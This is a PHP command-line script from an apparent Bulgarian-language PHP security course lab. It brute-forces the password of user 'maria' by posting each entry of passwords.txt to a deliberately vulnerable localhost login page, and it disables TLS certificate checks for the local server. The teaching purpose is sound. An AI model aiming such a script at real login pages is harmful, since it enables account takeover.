<?php
// Упражнение 2: подбор на парола (brute force).
// Стартира се от командния ред (ако php не е в PATH: C:\xampp\php\php.exe bruteforce.php):
//   от папката attacker/:   php bruteforce.php
// Изпробва паролите от passwords.txt за потребителя TARGET_USERNAME.

if (PHP_SAPI !== 'cli') {
    exit('Стартирайте скрипта от командния ред.');
}

// Адресът на login.php - трябва да съвпада с този, на който отваряте лабораторията в браузъра.
// Ако там пише https:// (XAMPP със SSL), оставете https; ако е http://, сменете само схемата.
// Променете и пътя, ако папката на курса е на друго място.
const LOGIN_URL = 'https://localhost/php-course-2025/week-11-php-mysql-smarty-security/vulnerable/login.php';
const TARGET_USERNAME = 'maria';

$passwords = file(__DIR__ . '/passwords.txt', FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);

foreach ($passwords as $attemptNumber => $password) {
    echo sprintf("[%d/%d] пробвам: %s%s", $attemptNumber + 1, count($passwords), $password, PHP_EOL);

    $curl = curl_init(LOGIN_URL);
    curl_setopt_array($curl, [
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => http_build_query(['username' => TARGET_USERNAME, 'password' => $password]),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HEADER         => true,    // нужни са заглавията - успешният вход пренасочва към index.php
        CURLOPT_TIMEOUT        => 5,       // не чака вечно, ако сървърът не отговаря
        CURLOPT_CONNECTTIMEOUT => 3,
        CURLOPT_SSL_VERIFYPEER => false,   // XAMPP ползва самоподписан сертификат за localhost
        CURLOPT_SSL_VERIFYHOST => false,   // проверката му се изключва само защото е локалният сървър
    ]);
    $response = curl_exec($curl);

    if ($response === false) {
        exit('Няма връзка с ' . LOGIN_URL . ' (' . curl_error($curl) . ')' . PHP_EOL
            . 'Проверете дали адресът и схемата (http/https) съвпадат с тези в браузъра.' . PHP_EOL);
    }

    if (preg_match('/^Location:\s*index\.php/mi', $response)) {
        printf("%sПаролата на %s е „%s“ - открита на опит %d.%s", PHP_EOL, TARGET_USERNAME, $password, $attemptNumber + 1, PHP_EOL);
        exit;
    }
}

echo 'Паролата не е в списъка (' . count($passwords) . ' опита).' . PHP_EOL;
